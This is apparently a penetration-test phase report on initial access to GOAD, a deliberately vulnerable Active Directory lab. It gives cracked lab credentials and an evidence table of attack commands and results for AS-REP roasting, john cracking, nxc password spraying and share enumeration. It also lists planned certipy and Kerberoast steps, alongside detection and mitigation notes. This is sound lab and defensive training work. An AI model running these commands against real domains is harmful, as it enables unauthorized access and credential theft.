# Phase 4.2 — Initial Access / Foothold

**Date completed:** 2026-06-27.
**Status:** ✅ Complete — 10 evidence records, gap-free numbering. **Two valid domain credentials obtained, validated across all 5 GOAD hosts.**
**Total size:** 1.1 GB (videos ~1.1 GB · images 5.9 MB · logs 44 KB · wordlists 24 KB · loot 12 KB).

## Outcome (the "we got in" line)

| Account | Domain | Password | Source |
|---|---|---|---|
| `brandon.stark` | `north.sevenkingdoms.local` | `iseedeadpeople` | AS-REP roast (4.2.02) → john crack (4.2.04) |
| `missandei`     | `essos.local`               | `fr3edom`        | AS-REP roast (4.2.03) → john crack (4.2.04) |

Both creds authenticate to SMB on **every host in both forests** (via cross-forest trust). Neither is WinRM-eligible (not in `Remote Management Users`). Saved to `_loot/credentials.txt` and used as the starting state for 4.3+.

## Cumulative findings (continues from 4.1; new IDs F-11 …)

| FID | Finding | Where | Severity |
|---|---|---|---|
| F-11 | Kerberos pre-auth disabled (UF_DONT_REQUIRE_PREAUTH) → AS-REP roastable | `brandon.stark@NORTH.SEVENKINGDOMS.LOCAL`, `missandei@ESSOS.LOCAL` | Critical (offline-crackable hash with no auth required) |
| F-12 | Weak passwords on AS-REP-roastable accounts | both above (`iseedeadpeople`, `fr3edom`) | Critical (cracks in <1s vs rockyou) |
| F-13 | Cross-forest authentication via trust | brandon.stark (north.*) and missandei (essos.*) both auth on hosts in the OTHER forest | Medium (expected with bi-directional trust; broadens lateral surface) |
| F-14 | AD Certificate Services exposed | `CertEnroll` share on KINGSLANDING (192.168.56.10) | High (ESC1–ESC8 candidates — drives 4.3 Certipy plan) |
| F-15 | Domain-user shares readable | `NETLOGON`, `SYSVOL` on KINGSLANDING / WINTERFELL / MEEREEN with brandon.stark creds | Low informational (legitimate, but enables GPP-style scavenging) |
| F-16 | No account lockout policy hit during spray | KINGSLANDING took ≥20 sequential failed logons without locking | Medium (enables future low-and-slow spraying) |

## Evidence index (gap-free)

| ID | Tool | Command | Result | Status |
|---|---|---|---|---|
| 4.2.01 | impacket-GetNPUsers | `… -dc-ip 192.168.56.10 -no-pass -usersfile users_sevenkingdoms.txt sevenkingdoms.local/` | 7/7 users have pre-auth required (no hashes) | ✅ |
| 4.2.02 | impacket-GetNPUsers | `… -dc-ip 192.168.56.11 -no-pass -usersfile users_north.txt north.sevenkingdoms.local/` | **`brandon.stark` AS-REP hash captured** (the other 10 = pre-auth required) | ✅ |
| 4.2.03 | impacket-GetNPUsers | `… -dc-ip 192.168.56.12 -no-pass -usersfile users_essos.txt essos.local/` | **`missandei` AS-REP hash captured** (the other 6 = pre-auth required) | ✅ |
| 4.2.04 | john | `john --format=krb5asrep --wordlist=rockyou.txt _loot/asrep_hashes.txt` | **2/2 cracked in <1 s**: `iseedeadpeople`, `fr3edom` | ✅ |
| 4.2.05 | nxc | `nxc smb 192.168.56.0/24 -u brandon.stark -p iseedeadpeople -d north.sevenkingdoms.local` | brandon authenticates on **all 5 hosts** (cross-forest) | ✅ |
| 4.2.06 | nxc | `nxc smb 192.168.56.0/24 -u missandei -p fr3edom -d essos.local` | missandei authenticates on **all 5 hosts** (cross-forest) | ✅ |
| 4.2.07 | nxc | `nxc winrm 192.168.56.0/24 -u brandon.stark -p iseedeadpeople -d north.sevenkingdoms.local` | All 5 → `[-]` not in Remote Management Users — no interactive shell yet | ✅ |
| 4.2.08 | nxc | `nxc smb 192.168.56.10 -u users_all.txt -p Welcome1 -d sevenkingdoms.local --continue-on-success` | 0 hits across 20 users | ✅ |
| 4.2.09 | nxc | `nxc smb 192.168.56.10 -u users_all.txt -p users_all.txt --no-bruteforce -d sevenkingdoms.local --continue-on-success` (username = password) | 0 hits across 20 users | ✅ |
| 4.2.10 | nxc | `nxc smb 192.168.56.10-12 -u brandon.stark -p iseedeadpeople -d north.sevenkingdoms.local --shares` | Lists IPC$/NETLOGON/SYSVOL (READ) on all 3 DCs + **`CertEnroll` on KINGSLANDING** | ✅ |

## Detection / Defense notes

| Technique | Detection signal | Mitigation |
|---|---|---|
| AS-REP roast (`-no-pass`) | Event **4768** on KDC with `Pre-Authentication Type = 0` for accounts that normally pre-auth. Bursty pattern across many usernames in seconds. | Disable the `Do not require Kerberos pre-authentication` flag on every account unless absolutely required; SIEM rule on `4768 PreAuthType=0`. |
| Offline crack of $krb5asrep$ | None on the network (offline) | Strong password policy (length ≥ 14, complexity, no dictionary base words); AES-only Kerberos (etype 18) is also brute-resistant compared to RC4 / etype 23 |
| nxc auth spray | Burst of **4625** failed logons on the DC, all from one source IP | Account lockout policy with thresholds and observation window; SIEM correlation on `4625 burst per IP` |
| nxc share enumeration | **5145** detailed share access events on the DC (NETLOGON, SYSVOL, IPC$) | Enable 5145 auditing; baseline expected enumerators; alert on unusual ones |
| WinRM probe | **4625** with `LogonType=3` against WSMan endpoint | Restrict WinRM to admin networks; reduce `Remote Management Users` membership |

## Re-records performed (per the "rewrite from scratch on error" rule)

- **4.2.04** — first attempt used hashcat which OOM'd (PoCL CPU device couldn't allocate; GOAD VMs eating most RAM). Re-recorded with john (which also worked great). Old hashcat take overwritten; only the working john take remains.
- **4.2.05** — first attempt used `nxc smb 192.168.56.10-12,22,23 …` (comma-separated mixed range). nxc accepts the dash range but not that comma combo → silently empty output. Re-recorded with `192.168.56.0/24`. Old broken take overwritten.

## Loot & wordlists

```
_loot/
├── asrep_hashes.txt    (2 lines: brandon.stark + missandei AS-REP $krb5asrep$23)
└── credentials.txt     (2 lines: cracked plaintext creds)

_wordlists/
├── users_sevenkingdoms.txt  (7 users)
├── users_north.txt          (11 users incl. sql_svc)
├── users_essos.txt          (7 users incl. sql_svc)
├── users_all.txt            (20 users, all forests, for spraying)
└── spray_passwords.txt      (15 common defaults — kept for repeated spray rounds)
```

## Deferred to 4.3 (Privilege Escalation)

- **Kerberoast `sql_svc`** (north + essos) — both are valid usernames with SPNs likely set; brandon.stark now has TGT-grant capability to request service tickets.
- **AD CS / Certipy enumeration** — `CertEnroll` exposed on KINGSLANDING. Run `certipy find -u brandon.stark@north.sevenkingdoms.local -p iseedeadpeople -dc-ip 192.168.56.10 -text`.
- **BloodHound collection** — first cred available now; ingest both forests' graphs via `bloodhound-python` to map paths to Domain Admin.
- **WinRM `Remote Management Users` membership lookup** — confirm which group(s) grant WinRM access on each host and target them.
- **MSSQL access attempts** — `nxc mssql 192.168.56.22 -u brandon.stark -p iseedeadpeople -d north.sevenkingdoms.local --local-auth`-style probes; if not, target via sql_svc after Kerberoast.

## Phase artifacts

```
4.2_initial-access/
├── MANIFEST.md
├── _loot/         credentials, hashes
├── _wordlists/    per-domain user lists + spray defaults
├── videos/   VID_4.2_{01..10}_<slug>.mp4   (HEVC 1080p30 CBR 40 Mbps)
├── images/   IMG_4.2_{01..10}_<slug>{a,b}.png
└── logs/     LOG_4.2_{01..10}_<slug>.txt
```
